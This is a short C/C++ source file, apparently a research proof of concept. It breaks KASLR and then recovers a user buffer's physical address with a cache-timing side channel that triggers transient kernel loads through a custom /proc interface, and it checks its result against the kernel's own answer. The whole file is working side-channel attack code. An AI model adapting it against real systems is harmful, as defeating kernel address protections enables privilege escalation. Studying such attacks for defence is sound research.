#include "kaslr_break.hpp"
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>

static inline void trigger(kva_t kaddr){ 
    int fd=open("/proc/preload_time/transiently_load",O_WRONLY); 
    dprintf(fd,"0x%llx\n",(unsigned long long)kaddr); 
    close(fd); 
}

static inline uint64_t get_physaddr_from_kernel(void* va)
{
    char in[32], out[32];
    int fd; ssize_t n;
    snprintf(in, sizeof(in), "0x%lx\n", (unsigned long)va);
    fd = open("/proc/preload_time/phys_addr", O_WRONLY);
    if (fd >= 0) { write(fd, in, strlen(in)); close(fd); }
    fd = open("/proc/preload_time/phys_addr", O_RDONLY);
    if (fd < 0) return (uint64_t)-1;
    n = read(fd, out, sizeof(out)-1); close(fd);
    if (n <= 0) return (uint64_t)-1;
    out[n] = '\0';
    unsigned long long pa = 0; sscanf(out, "%llx", &pa);
    return (uint64_t)pa;
}

kva_t direct_map()
{
    static kva_t dm_base = 0;
    if (dm_base == 0) {
        dm_base = kaslr_break();
    }
    return dm_base;
}

kva_t va_to_pa(void* va)
{
    constexpr int N_ROUNDS = 10000;
    kva_t kaddr = 0;
    void* uaddr = va;
    uint64_t count = 0;
    kva_t dm_base = direct_map();
    kva_t pa = 0;

    for (pa = (kva_t)uaddr & 0xfff; pa < MEMTOTAL; pa += 0x1000)
    {
        kaddr = dm_base + pa;
        count = 0;
        uint64_t time = 0;
        // step_start();
        for (int i = 0; i < 3; i++) {
            clflush(uaddr); cpuid();
            trigger(kaddr); cpuid();
            count += time_access(uaddr) < CACHE_THRES; cpuid();   
        }
        // step_end();
        if (count >= 2) break;
    }
    
    return pa;
}

void test_va_to_pa()
{
    char* buffer = (char*)malloc(4096);
    memset(buffer, 'A', 4096);

    kva_t pa = va_to_pa(buffer);
    kva_t pa_kernel = get_physaddr_from_kernel(buffer);

    printf("[+] Userland VA: %p\n", buffer);
    printf("[+] Resolved PA: 0x%lx\n", pa);
    printf("[+] Kernel PA:   0x%lx\n", pa_kernel);

    if (pa == pa_kernel) {
        printf("[+] Success: Resolved PA matches kernel PA!\n");
    } else {
        printf("[-] Failure: Resolved PA does not match kernel PA.\n");
    }

    free(buffer);
}

int main(void)
{
    test_va_to_pa();
    return 0;
}

